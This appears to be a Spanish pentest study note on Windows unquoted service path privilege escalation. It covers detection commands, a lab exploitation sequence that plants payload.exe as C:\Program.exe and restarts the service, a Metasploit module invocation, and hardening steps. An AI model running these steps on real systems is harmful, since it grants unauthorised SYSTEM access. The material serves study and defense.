---
tags: [pentest, privesc, windows, servicios, unquoted-path]
---

# Unquoted Service Paths

Vulnerabilidad clásica: un servicio con `BINARY_PATH_NAME` **sin comillas** y con **espacios** en la ruta. Windows resuelve el ejecutable probando rutas intermedias; si puedes escribir en alguna, ejecutas código como SYSTEM.

## Cómo funciona

Servicio configurado como:

```text
C:\Program Files\Mi App\service.exe
```

Sin comillas, `CreateProcess` intenta en este orden:

1. `C:\Program.exe`
2. `C:\Program Files\Mi.exe`
3. `C:\Program Files\Mi App\service.exe` ← el legítimo

Si tu usuario puede crear `C:\Program.exe` o `C:\Program Files\Mi.exe`, **ese** se ejecuta con los privilegios del servicio (normalmente SYSTEM) al reiniciarlo.

## Detección

```powershell
# Para qué sirve: listar servicios cuyo ImagePath contiene espacios y NO empieza por "
Get-CimInstance Win32_Service |
  Where-Object { $_.PathName -match ' ' -and $_.PathName -notmatch '^"' } |
  Select-Object Name, PathName, StartMode, StartName
```

```cmd
:: Para qué sirve: ver la ruta exacta y la cuenta de un servicio
sc qc NombreServicio
:: Para qué sirve: comprobar si puedes escribir en las rutas candidatas
icacls "C:\"
icacls "C:\Program Files\"
icacls "C:\Program Files\Mi App\"
```

Condiciones que deben darse **todas**:
- [ ] Ruta **sin comillas** y con al menos un espacio.
- [ ] Puedes escribir en `C:\` o en un directorio intermedio (`Users:(M)` / `Everyone:(M)` / `S:(M)`).
- [ ] Puedes reiniciar el servicio (`sc stop` + `sc start`) **o** el servicio se reinicia solo / arranca al boot.
- [ ] El servicio corre como `LocalSystem` o cuenta privilegiada.

## Explotación en laboratorio

```bat
:: 1) Crear el ejecutable en la ruta intermedia que sí puedes escribir
copy C:\Windows\Temp\payload.exe "C:\Program.exe"
:: o: copy C:\Windows\Temp\payload.exe "C:\Program Files\Mi.exe"

:: 2) Reiniciar el servicio (si no tienes permiso, reinicia la máquina en lab)
sc stop NombreServicio
sc start NombreServicio

:: 3) Verificar
whoami
:: 4) Limpiar el archivo creado
del "C:\Program.exe"
```

Metasploit (lab aislado):

```msf
use exploit/windows/local/unquoted_service_path
set SESSION <id>
set PATH "C:\Program.exe"
run
```

## Defensa

```powershell
# 1) Poner SIEMPRE comillas en ImagePath
sc config NombreServicio binPath= "\"C:\Program Files\Mi App\service.exe\""
# 2) Quitar permisos de escritura a Users/Everyone en C:\ y Program Files
icacls "C:\Program Files\" /inheritance:r /grant:r "SYSTEM:(OI)(CI)F" "Administrators:(OI)(CI)F"
# 3) AppLocker / WDAC: bloquear ejecución desde la raíz de C:\ y Program Files
```

Ver [[08-PRIVESC-WINDOWS/Service Misconfigurations|Service Misconfigurations]] y [[08-PRIVESC-WINDOWS/DLL Hijacking|DLL Hijacking]].
